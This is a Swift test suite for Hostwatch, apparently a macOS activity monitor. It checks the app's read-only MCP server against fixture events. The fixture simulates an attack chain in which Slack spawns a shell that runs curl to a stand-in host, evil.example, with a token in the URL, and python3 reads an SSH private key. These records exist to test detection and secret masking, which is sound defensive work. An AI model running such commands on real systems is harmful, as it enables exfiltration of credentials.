import Foundation
import Testing
@testable import Hostwatch

/// The read-only MCP server, driven with JSON-RPC lines against a fixture data folder.
@Suite(.serialized) struct MCPServerTests {
    let now = Date(timeIntervalSince1970: 1_800_000_000)
    let dir: URL
    let server: MCPServer

    init() throws {
        _ = TestEnv.ready
        let now = Date(timeIntervalSince1970: 1_800_000_000)
        let dir = FileManager.default.temporaryDirectory.appendingPathComponent("hostwatch-mcp-\(UUID().uuidString)")
        let history = dir.appendingPathComponent("History")
        try FileManager.default.createDirectory(at: history, withIntermediateDirectories: true)
        let iso = ISO8601DateFormatter()
        iso.formatOptions = [.withInternetDateTime, .withFractionalSeconds]
        func ts(_ minutesAgo: Double) -> String { iso.string(from: now.addingTimeInterval(-minutesAgo * 60)) }
        let events: [[String: Any]] = [
            ["kind": "exec", "pid": 100, "ppid": 1, "name": "Slack", "proc": "/Applications/Slack.app/Contents/MacOS/Slack",
             "target": "/Applications/Slack.app/Contents/MacOS/Slack", "parent": "/sbin/launchd", "args": "", "ts": ts(120)],
            ["kind": "exec", "pid": 200, "ppid": 100, "name": "sh", "proc": "/bin/sh", "target": "/bin/sh",
             "parent": "/Applications/Slack.app/Contents/MacOS/Slack", "args": "sh -c 'curl https://h/x?token=abc123'", "ts": ts(60)],
            ["kind": "exec", "pid": 300, "ppid": 200, "name": "curl", "proc": "/usr/bin/curl", "target": "/usr/bin/curl",
             "parent": "/bin/sh", "args": "curl -s https://evil.example/p", "ts": ts(59)],
            ["kind": "net", "pid": 300, "ppid": 200, "name": "curl", "proc": "/usr/bin/curl", "target": "93.184.216.34:443",
             "extra": "TCP", "host": "evil.example", "host_src": "dns", "ts": ts(58)],
            ["kind": "file", "pid": 400, "ppid": 1, "name": "python3", "proc": "/opt/homebrew/bin/python3",
             "target": FileManager.default.homeDirectoryForCurrentUser.path + "/.ssh/id_ed25519", "extra": "r", "ts": ts(30)],
            ["kind": "exec", "pid": 200, "ppid": 1, "name": "reused", "proc": "/usr/bin/true", "target": "/usr/bin/true",
             "parent": "/sbin/launchd", "args": "", "ts": ts(10)],            // pid 200 reused later
            ["kind": "file", "pid": 500, "ppid": 1, "name": "old", "proc": "/x", "target": "/old", "extra": "r", "ts": ts(3 * 24 * 60)],
            // Not an event: the collector's network map, kept in history too.
            ["kind": "netmap", "neighbors": [["ip": "192.168.1.1", "mac": "aa:bb:cc:dd:ee:ff"]], "ts": ts(5)],
        ]
        let lines = try events.map { String(decoding: try JSONSerialization.data(withJSONObject: $0), as: UTF8.self) }
        let historyFile = history.appendingPathComponent("activity-20270112-000000-000.jsonl")
        try (lines.joined(separator: "\n") + "\n").write(to: historyFile, atomically: true, encoding: .utf8)
        // The file was last written "now" on the test clock (the server skips files older than a range).
        try FileManager.default.setAttributes([.modificationDate: now], ofItemAtPath: historyFile.path)
        let enc = JSONEncoder()
        enc.dateEncodingStrategy = .iso8601
        struct Patterns: Encodable { var entries: [SignatureEntry]; var processRules: [SignatureEntry] }
        func entry(_ process: String, _ pattern: String, _ status: SignatureStatus, _ risk: PatternRisk) -> SignatureEntry {
            SignatureEntry(id: "net|\(process)|\(pattern)", kind: .net, process: process, pattern: pattern, count: 7, risk: risk,
                           firstSeen: now, lastSeen: now, status: status, source: status == .unclassified ? nil : "claude",
                           note: nil, exampleName: "x", examplePid: 1, exampleProc: process, exampleTarget: "t",
                           exampleExtra: "TCP", exampleParent: "", exampleHost: nil, exampleHostSource: nil)
        }
        try enc.encode(Patterns(entries: [entry("/usr/bin/curl", "TCP internet:443", .suspicious, .normal),
                                          entry("/opt/homebrew/bin/python3", "TCP internet:443", .unclassified, .high),
                                          entry("/Applications/Slack.app/Contents/MacOS/Slack", "TCP internet:443", .safe, .routine)],
                                processRules: []))
            .sealed(to: dir.appendingPathComponent("signatures-v2.json"))
        var story = Story(rootPid: 200, originName: "Slack", originPath: "/Applications/Slack.app/Contents/MacOS/Slack", origin: .app)
        let shStart = ActivityEvent(kind: .exec, time: "", pid: 200, ppid: 100, name: "sh", proc: "/bin/sh",
                                    target: "/bin/sh", extra: "", parent: "", args: "sh -c x")
        story.steps = [StoryStep(shStart, stage: .appShell, note: "Slack started sh", date: now)]
        story.fired = true; story.severity = .dangerous; story.lastSeen = now
        try enc.encode([story]).sealed(to: dir.appendingPathComponent("stories.json"))
        let domains = [DomainRecord(domain: "evil.example", firstSeen: now.addingTimeInterval(-3600), lastSeen: now, count: 1,
                                    programs: ["curl"], hosts: ["evil.example"], baseline: false),
                       DomainRecord(domain: "slack.com", firstSeen: now.addingTimeInterval(-90_000), lastSeen: now, count: 40,
                                    programs: ["Slack"], hosts: ["app.slack.com"], baseline: true)]
        try enc.encode(domains).sealed(to: dir.appendingPathComponent("domains.json"))
        // Minute process lists for the last 70 minutes: Slack all along; its sh (pid 200) for minutes 60…55 ago.
        let lists = ProcessHistory(directory: history)
        var writer = ProcessHistory.WriterState()
        func proc(_ pid: Int, _ ppid: Int, _ name: String, _ path: String, _ args: String, startMinutesAgo: Double,
                  cpu: Double, mem: Int64, written: Int64) -> RunningProcessInfo {
            RunningProcessInfo(pid: pid, ppid: ppid, start: now.addingTimeInterval(-startMinutesAgo * 60).timeIntervalSince1970,
                               uid: 501, user: "alex", name: name, path: path, args: args, cpu: nil, cpuTime: cpu, mem: mem,
                               threads: 4, written: written)
        }
        for minute in stride(from: 70, through: 0, by: -1) {
            let t = now.addingTimeInterval(-Double(minute) * 60)
            var list = [proc(100, 1, "Slack", "/Applications/Slack.app/Contents/MacOS/Slack", "", startMinutesAgo: 120,
                             cpu: 100 + Double(70 - minute), mem: 300_000_000 + Int64(70 - minute) * 1_000_000,
                             written: Int64(70 - minute) * 2_000_000)]
            if minute <= 60 && minute >= 55 {
                list.append(proc(200, 100, "sh", "/bin/sh", "sh -c 'curl https://h/x?token=abc123'", startMinutesAgo: 60,
                                 cpu: Double(60 - minute) * 0.5, mem: 2_000_000, written: 0))
            }
            let day = MetricsArchive.dayName(t)
            lists.archive.append(line: ProcessHistory.line(for: list, at: t.timeIntervalSince1970, day: day, state: &writer), day: day)
        }
        self.dir = dir
        server = MCPServer(data: MCPDataSource(support: dir, history: history), version: "test", now: { now })
    }

    func call(_ tool: String, _ args: [String: Any] = [:]) throws -> (text: String, isError: Bool) {
        let req = try JSONSerialization.data(withJSONObject: ["jsonrpc": "2.0", "id": 7, "method": "tools/call",
                                                              "params": ["name": tool, "arguments": args]])
        let reply = try #require(server.handle(String(decoding: req, as: UTF8.self)))
        let obj = try #require(try JSONSerialization.jsonObject(with: Data(reply.utf8)) as? [String: Any])
        let result = try #require(obj["result"] as? [String: Any])
        let text = try #require((result["content"] as? [[String: Any]])?.first?["text"] as? String)
        return (text, result["isError"] as? Bool ?? false)
    }

    @Test func compressedHistoryGivesTheSameAnswers() throws {
        let queries: [(String, [String: Any])] = [("search_events", ["query": "curl", "since": "7d"]),
                                                  ("search_events", ["kind": "file", "since": "7d"]),
                                                  ("process_tree", ["pid": 300]),
                                                  ("search_events", ["since": "30m"])]
        let before = try queries.map { try call($0.0, $0.1).text }
        let file = dir.appendingPathComponent("History/activity-20270112-000000-000.jsonl")
        try HistoryFiles.compress(file, blockBytes: 300)               // several tiny blocks
        #expect(!FileManager.default.fileExists(atPath: file.path))
        let after = try queries.map { try call($0.0, $0.1).text }
        #expect(after == before)
    }

    /// Found events come with their processes' CPU: at each moment when it ran across two lists, and as a chart.
    @Test func eventsComeWithTheirCPU() throws {
        let found = try call("search_events", ["since": "90m"]).text
        #expect(found.contains("CPU of their processes") && found.contains("- sh (200): highest"))   // named as recorded, not "reused"
        #expect(!found.contains("token=abc123"))                                                    // still masked
        // A range in this Mac's clock time, as a person says it: only what happened inside it.
        let local = DateFormatter()
        local.dateFormat = "yyyy-MM-dd HH:mm:ss"
        let range = try call("search_events", ["since": local.string(from: now.addingTimeInterval(-61 * 60)), "until": local.string(from: now.addingTimeInterval(-57.5 * 60))]).text
        #expect(range.hasPrefix("3 event(s)") && range.contains("curl") && !range.contains("python3"))
        let none = try call("search_events", ["kind": "file", "since": "7d"]).text
        #expect(!none.contains("CPU of their processes"))                                           // nothing recorded around them
    }

    @Test func handshakeAndToolList() throws {
        let initReply = try #require(server.handle(#"{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2025-03-26"}}"#))
        #expect(initReply.contains(#""protocolVersion":"2025-03-26""#))
        #expect(server.handle(#"{"jsonrpc":"2.0","method":"notifications/initialized"}"#) == nil)
        let list = try #require(server.handle(#"{"jsonrpc":"2.0","id":2,"method":"tools/list"}"#))
        let tools = try #require((try JSONSerialization.jsonObject(with: Data(list.utf8)) as? [String: Any])?["result"] as? [String: Any])
        let defs = try #require(tools["tools"] as? [[String: Any]])
        #expect(defs.count == 19)
        #expect(defs.allSatisfy { (($0["annotations"] as? [String: Any])?["readOnlyHint"] as? Bool) == true })
        // Everything a client loads into its context up front stays small: instructions and the tool list, without the
        // output schemas (a client checks answers against those, its model never sees them).
        let seen = try JSONSerialization.data(withJSONObject: defs.map { $0.filter { $0.key != "outputSchema" } }, options: [.withoutEscapingSlashes]).count
        print("MCP context: instructions \(MCPServer.instructions.count) chars, tool list \(seen) bytes")
        #expect(MCPServer.instructions.count <= 800)
        #expect(seen <= 11_500)
    }

    @Test func protocolErrors() throws {
        #expect(server.handle("not json")?.contains("-32700") == true)
        #expect(server.handle(#"{"jsonrpc":"2.0","id":3,"method":"sampling/createMessage"}"#)?.contains("-32601") == true)
        #expect(server.handle(#"{"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"no_such_tool"}}"#)?.contains("-32602") == true)
        #expect(server.handle(#"[{"jsonrpc":"2.0","id":3,"method":"ping"}]"#)?.contains("-32600") == true)
    }

    @Test func searchEventsByTextKindTimeAndMasksSecrets() throws {
        let curl = try call("search_events", ["query": "curl", "since": "24h"])
        #expect(curl.text.contains("curl -s https://evil.example/p"))
        #expect(curl.text.contains("token=[REDACTED]") && !curl.text.contains("abc123"))
        #expect(!curl.text.contains("/old"))                                  // outside the range
        let net = try call("search_events", ["kind": "net"])
        #expect(net.text.contains("evil.example [93.184.216.34:443]"))
        #expect(!net.text.contains("exec "))
        let ssh = try call("search_events", ["query": "~/.ssh"])               // ~ expands
        #expect(ssh.text.contains("python3 (pid 400"))
        let old = try call("search_events", ["since": "7d", "query": "/old"])
        #expect(old.text.contains("/old"))
        #expect(try call("search_events", ["since": "next tuesday"]).isError)
        let router = try call("search_events", ["query": "192.168.1.1"])      // only in the network map's report
        #expect(!router.text.contains("netm") && !router.isError)
    }

    @Test func patternsStoriesDomains() throws {
        let flagged = try call("search_patterns", ["status": "flagged"]).text
        #expect(flagged.contains("[suspicious/normal]") && !flagged.contains("Slack"))
        #expect(try call("search_patterns", ["risk": "high"]).text.contains("[new/high]"))
        let stories = try call("list_stories").text
        #expect(stories.contains("#1 [dangerous] Slack → sh"))
        #expect(try call("get_story", ["id": "#1"]).text.contains("[App started a shell]"))
        #expect(try call("get_story", ["id": "9"]).isError)
        let newOnly = try call("list_domains", ["only_new": true]).text
        #expect(newOnly.contains("evil.example  [NEW]") && !newOnly.contains("slack.com"))
    }

    @Test func processTreeRespectsPidReuse() throws {
        let tree = try call("process_tree", ["pid": 300]).text
        #expect(tree.contains("↑ 200  /bin/sh"))            // the sh that really started curl
        #expect(tree.contains("↑ 100  /Applications/Slack.app"))
        #expect(!tree.contains("/usr/bin/true"))            // pid 200 reused later: not an ancestor
        #expect(tree.contains("evil.example"))              // its connection
    }

    /// A history file that was just started (compressed, no finished block yet) is the newest: the search must look
    /// past it, not stop there.
    @Test func aJustStartedHistoryFileDoesNotHideOlderOnes() throws {
        let history = dir.appendingPathComponent("History")
        for ext in ["gz", "blocks"] {
            FileManager.default.createFile(atPath: history.appendingPathComponent("activity-20270115-090000-000.jsonl.\(ext)").path,
                                           contents: Data())
        }
        let found = try call("search_events", ["query": "curl", "since": "2h"])
        #expect(found.text.contains("evil.example"))
        #expect(try call("find_processes", ["query": "curl", "since": "2h"]).text.contains("300  curl"))
    }

    @Test func findProcessesInARange() throws {
        let all = try call("find_processes", ["since": "2h"])
        #expect(!all.isError)
        #expect(all.text.contains("100  Slack (alex, parent 1)") && all.text.contains("still running"))
        #expect(all.text.contains("200  sh") && all.text.contains("last seen"))
        // curl lived under a minute: only its recorded start.
        #expect(all.text.contains("300  curl") && all.text.contains("not in a minute list"))
        #expect(!all.text.contains("abc123"))                              // secrets masked
        let curl = try call("find_processes", ["query": "curl", "since": "2h"])
        #expect(curl.text.contains("300  curl") && !curl.text.contains("100  Slack"))
        let byPid = try call("find_processes", ["query": "100", "since": "2h"])
        #expect(byPid.text.contains("100  Slack") && !byPid.text.contains("300  curl"))
        let earlier = try call("find_processes", ["since": "2h", "until": "65m"])
        #expect(earlier.text.contains("100  Slack") && !earlier.text.contains("200  sh"))
    }

    /// "Top 5 by CPU": the question no tool could answer, since none ranked processes by use.
    @Test func topProcessesRankByUse() throws {
        let now = try call("top_processes")
        #expect(!now.isError && now.text.contains("1. 1.7% CPU  100  Slack"))          // a second of CPU a minute
        #expect(!now.text.contains("sh (alex"))                                          // ended an hour ago
        let then = try call("top_processes", ["at": "57m", "by": "memory"])
        #expect(then.text.contains("1. ") && then.text.contains("2. ") && then.text.contains("200  sh"))
        let range = try call("top_processes", ["since": "2h", "limit": 1])
        #expect(range.text.contains("1. 70.0 s of CPU  100  Slack") && !range.text.contains("2. "))
        #expect(!(try call("top_processes", ["since": "2h"])).text.contains("abc123"))  // secrets masked
        #expect(try call("top_processes", ["at": "10d"]).isError)
    }

    /// "Show Slack's CPU usage": the whole app over time, as numbers to say and lines to draw.
    @Test func usageAddsUpAProgramOverTime() throws {
        let slack = try call("process_usage", ["programs": "slack"])
        #expect(!slack.isError && slack.text.contains("slack between") && slack.text.contains("1 processes, 1 running now"), "\(slack.text)")
        #expect(slack.text.contains("Together: average 1.7% CPU, highest 1.7% CPU"))
        let data = try #require(server.callTool("process_usage", ["programs": ["Slack", "sh"], "since": "65m", "by": "memory"])["structuredContent"] as? [String: Any])
        let series = try #require(data["series"] as? [[String: Any]]), times = try #require(data["times"] as? [String])
        #expect(series.map { $0["name"] as? String } == ["Slack", "sh"] && times.count > 25 && times.count <= GroupUsage.mostPoints + 1)
        #expect(series.allSatisfy { ($0["cpu_percent"] as? [Any])?.count == times.count } && data["truncated"] == nil)
        #expect(try call("process_usage", ["programs": "nothing-like-it"]).isError && call("process_usage", ["since": "30d"]).isError)
        #expect(!(try call("process_usage", ["since": "2h"])).text.contains("abc123"))
    }

    @Test func traceAProcessAndItsTree() throws {
        let sh = try call("trace_process", ["pid": 200, "at": "58m"])           // the first pid 200: Slack's shell
        #expect(!sh.isError)
        #expect(sh.text.contains("Started by: 100 Slack"))
        #expect(sh.text.contains("Children: 1") && sh.text.contains("↳ 300 curl"))
        #expect(sh.text.contains("hosts: evil.example"))                     // its child's connection
        #expect(sh.text.contains("Resources (") && sh.text.contains("minute lists"))
        #expect(!sh.text.contains("abc123"))
        let alone = try call("trace_process", ["pid": 200, "at": "58m", "children": false])
        #expect(!alone.text.contains("evil.example"))
        let reused = try call("trace_process", ["pid": 200])                    // the latest pid 200: /usr/bin/true
        #expect(reused.text.contains("/usr/bin/true") && !reused.text.contains("↳ 300 curl"))
        #expect(try call("trace_process", ["pid": 99999]).isError)
    }

    @Test func overviewAndSigning() throws {
        let o = try call("hostwatch_overview").text
        #expect(o.contains("Patterns: 3 total") && o.contains("1 new (1 high-risk)") && o.contains("Stories: 1 open"))
        #expect(o.contains("Domains: 2 known · 1 new"))
        let s = try call("signing_info", ["path": "/bin/ls"]).text
        #expect(s.contains("Apple: true") && s.contains("Signature valid: yes"))
    }
}

extension Data {
    /// A fixture written as the app writes it: sealed (a plain file is one Hostwatch didn't write, and is refused).
    func sealed(to url: URL) throws { try Vault.shared.write(self, to: url) }
}
